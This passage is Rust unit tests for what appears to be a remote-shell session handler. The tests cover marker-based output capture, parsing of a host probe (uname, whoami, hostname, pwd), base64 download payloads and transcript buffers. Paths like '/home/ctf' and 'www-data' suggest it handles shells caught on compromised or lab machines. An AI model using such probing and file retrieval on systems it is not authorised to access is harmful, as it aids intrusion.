        assert_eq!(clean_output(&cap.text), "line1\nline2");
    }

    #[test]
    fn capture_waits_for_complete_begin_line() {
        // Marker seen at the very end of the buffer without a newline: must not commit yet,
        // because the echoed command could still grow (`; { ...`).
        let echoed = format!("echo {BEGIN}");
        assert!(find_begin_content(echoed.as_bytes(), BEGIN).is_none());
        let partial = BEGIN;
        assert!(find_begin_content(partial.as_bytes(), BEGIN).is_none());
        let done = format!("{BEGIN}\n");
        assert_eq!(find_begin_content(done.as_bytes(), BEGIN), Some(done.len()));
    }

    #[test]
    fn capture_partial_begin_marker_split_across_chunks() {
        let full = format!("noise\r\n{BEGIN}\r\nout\r\n{END}\r\n");
        let mut acc = Vec::new();
        let mut saw_complete = false;
        for chunk in full.as_bytes().chunks(3) {
            acc.extend_from_slice(chunk);
            if extract_capture(&acc, BEGIN, END).complete {
                saw_complete = true;
                break;
            }
        }
        assert!(saw_complete);
        let cap = extract_capture(&acc, BEGIN, END);
        assert_eq!(clean_output(&cap.text), "out");
    }

    #[test]
    fn capture_handles_command_output_without_trailing_newline() {
        let raw = format!("{BEGIN}\r\nprintf-out{END}\r\n");
        let cap = extract_capture(raw.as_bytes(), BEGIN, END);
        assert!(cap.complete);
        assert_eq!(clean_output(&cap.text), "printf-out");
    }

    #[test]
    fn capture_without_begin_returns_raw_buffer() {
        let raw = b"shell not ready yet\n";
        let cap = extract_capture(raw, BEGIN, END);
        assert!(!cap.complete);
        assert_eq!(clean_output(&cap.text), "shell not ready yet");
    }

    #[test]
    fn trim_capture_keeps_buffer_bounded() {
        let mut acc = Vec::new();
        acc.extend_from_slice(format!("{BEGIN}\n").as_bytes());
        let big = vec![b'x'; MAX_RUN_CAPTURE + 5000];
        acc.extend_from_slice(&big);
        trim_capture(&mut acc, BEGIN);
        assert!(acc.len() <= MAX_RUN_CAPTURE);
        // The begin-marker line is kept; only the content is trimmed to the newest bytes.
        assert!(acc.starts_with(BEGIN.as_bytes()));
        assert!(acc.ends_with(b"xxxx"));
        // A later end marker is still found in the trimmed buffer.
        acc.extend_from_slice(format!("{END}\n").as_bytes());
        let cap = extract_capture(&acc, BEGIN, END);
        assert!(cap.complete);
        assert!(cap.text.ends_with("xxxx"));
    }

    #[test]
    fn probe_marker_detection_ignores_the_echoed_probe_line() {
        // bash -i echoing the probe line must not count as the marker output.
        assert!(!probe_marker_seen(
            b"bob@host:/$ echo __CONCH_PROBE__; uname -s 2>/dev/null; whoami\r\n",
            PROBE_MARKER
        ));
        assert!(!probe_marker_seen(
            b"echo __CONCH_PROBE__; uname -s 2>/dev/null\r\n",
            PROBE_MARKER
        ));
        // The real marker output: plain, prompt-prefixed, or cmd.exe (`; uname ...` tail).
        assert!(probe_marker_seen(b"__CONCH_PROBE__\r\n", PROBE_MARKER));
        assert!(probe_marker_seen(b"$ __CONCH_PROBE__\n", PROBE_MARKER));
        assert!(probe_marker_seen(
            b"__CONCH_PROBE__; uname -s 2>/dev/null; whoami\r\n",
            PROBE_MARKER
        ));
        // Windows second probe output (trailing space) is detected too.
        assert!(probe_marker_seen(
            b"__CONCH_PROBE2__ \r\n",
            WIN_PROBE_MARKER
        ));
        assert!(!probe_marker_seen(
            b"echo __CONCH_PROBE2__ & whoami & hostname & cd\r\n",
            WIN_PROBE_MARKER
        ));
    }

    #[test]
    fn probe_unix_full() {
        let raw = format!("{PROBE_COMMAND}\n{PROBE_MARKER}\nLinux\nroot\nweb01\n/home/root\n");
        let info = parse_probe(&raw);
        assert_eq!(info.os, "unix");
        assert_eq!(info.user, "root");
        assert_eq!(info.host, "web01");
        assert_eq!(info.cwd, "/home/root");
    }

    #[test]
    fn probe_unix_with_prompt_and_crlf() {
        let raw = format!("$ {PROBE_MARKER}\r\nDarwin\r\nalice\r\nmac\r\n/Users/alice\r\n$ ");
        let info = parse_probe(&raw);
        assert_eq!(
            info,
            ProbeInfo {
                os: "unix".into(),
                user: "alice".into(),
                host: "mac".into(),
                cwd: "/Users/alice".into()
            }
        );
    }

    #[test]
    fn probe_windows_cmd_echo() {
        let raw = format!(
            "C:\\Users\\bob>{PROBE_COMMAND}\r\n{PROBE_MARKER}; uname -s 2>/dev/null; whoami 2>/dev/null || id -un 2>/dev/null; hostname 2>/dev/null; pwd 2>/dev/null\r\nC:\\Users\\bob>"
        );
        let info = parse_probe(&raw);
        assert_eq!(info.os, "windows");
        assert!(info.user.is_empty());
    }

    #[test]
    fn probe_windows_without_prompt() {
        let raw = format!("{PROBE_MARKER}; uname -s 2>/dev/null; whoami 2>/dev/null\r\n");
        assert_eq!(parse_probe(&raw).os, "windows");
    }

    #[test]
    fn probe_empty_or_garbage_is_unknown() {
        assert_eq!(parse_probe("").os, "unknown");
        assert_eq!(parse_probe("bash: something: not found\n").os, "unknown");
    }

    #[test]
    fn probe_partial_output_uses_path_heuristic() {
        // PATH-less shell: only the `pwd` builtin answered.
        let raw = format!("{PROBE_MARKER}\n/home/ctf\n");
        let info = parse_probe(&raw);
        assert_eq!(info.os, "unix");
        assert_eq!(info.cwd, "/home/ctf");
        assert!(info.user.is_empty());

        // uname + pwd only.
        let raw = format!("{PROBE_MARKER}\nLinux\n/var/www\n");
        let info = parse_probe(&raw);
        assert_eq!(info.os, "unix");
        assert_eq!(info.cwd, "/var/www");
        assert!(info.user.is_empty());
        assert!(info.host.is_empty());

        // user + pwd only.
        let raw = format!("{PROBE_MARKER}\nwww-data\n/var/www\n");
        let info = parse_probe(&raw);
        assert_eq!(info.user, "www-data");
        assert_eq!(info.cwd, "/var/www");
    }

    #[test]
    fn windows_second_probe_is_parsed() {
        let raw = format!(
            "{WIN_PROBE_MARKER} \r\ndesk\\bob\r\nDESKTOP-1\r\nC:\\Users\\bob\r\nC:\\Users\\bob>"
        );
        let (user, host, cwd) = parse_windows_probe(&raw);
        assert_eq!(user, "desk\\bob");
        assert_eq!(host, "DESKTOP-1");
        assert_eq!(cwd, "C:\\Users\\bob");
        assert_eq!(
            parse_windows_probe("nothing here"),
            (String::new(), String::new(), String::new())
        );
    }

    #[test]
    fn tty_detection() {
        assert!(looks_like_tty("/dev/pts/0"));
        assert!(looks_like_tty("/dev/ttys003\n"));
        assert!(!looks_like_tty("not a tty"));
        assert!(!looks_like_tty("tty: command not found"));
        assert!(!looks_like_tty(""));
    }

    #[test]
    fn rc_line_is_split_from_download_payload() {
        let (payload, rc) = split_rc("aGVsbG8=\n__CONCH_RC__0");
        assert_eq!(payload, "aGVsbG8=");
        assert_eq!(rc, Some(0));

        let (payload, rc) = split_rc("__CONCH_RC__1");
        assert_eq!(payload, "");
        assert_eq!(rc, Some(1));

        let (payload, rc) = split_rc("aGVs\nbG8=\n__CONCH_RC__0\n");
        assert_eq!(payload, "aGVs\nbG8=");
        assert_eq!(rc, Some(0));

        assert_eq!(split_rc("no rc here"), ("no rc here".to_string(), None));
    }

    #[test]
    fn transcript_ring_is_capped_and_keeps_the_tail() {
        let mut t = Transcript::new(16);
        t.push(b"0123456789");
        t.push(b"abcdefghij");
        assert_eq!(t.buf.len(), 16);
        assert_eq!(t.tail_bytes(4), b"ghij");
        assert_eq!(t.tail_bytes(100), b"456789abcdefghij");
        t.push(b"0123456789abcdefghij");
        assert_eq!(t.buf.len(), 16);
        assert_eq!(t.buf, b"456789abcdefghij");
    }

    #[test]
    fn session_id_parsing() {
        assert_eq!(parse_session_key("s1"), Some(1));
        assert_eq!(parse_session_key("s42"), Some(42));
        assert_eq!(parse_session_key(" s7 "), Some(7));
        assert_eq!(parse_session_key("1"), None);
        assert_eq!(parse_session_key("s"), None);
        assert_eq!(parse_session_key("s1x"), None);
        assert_eq!(parse_session_key("s-1"), None);
    }

    #[tokio::test]
    async fn transcript_lines_returns_requested_tail() {
        let session = test_session();
        session.on_data(b"one\ntwo\r\nthree\nfour\n");
        assert_eq!(session.transcript_lines(2), ("three\nfour".to_string(), 2));
        assert_eq!(session.transcript_lines(10).1, 4);
        assert_eq!(session.transcript_lines(0), (String::new(), 0));
        let tail = session.transcript_tail(6);
        assert!(tail.ends_with("four\n"));
        assert!(tail.len() <= 6);
        let info = session.info();
        assert_eq!(info.bytes_rx, 20);
        assert!(info.last_activity > 0);
    }

    fn test_session() -> Session {
        let (tx, _) = broadcast::channel(16);
        Session {
            key: 1,
            id: "s1".into(),
            inner: Mutex::new(Inner {
                info: SessionInfo {
                    id: "s1".into(),
                    ..Default::default()
                },
                transcript: Transcript::new(1024),
                log: None,
                tx: Some(tx),
            }),
            writer: AsyncMutex::new(None),
            cmd_lock: AsyncMutex::new(()),
            reader: Mutex::new(None),
            setup: Mutex::new(None),
        }
    }
}
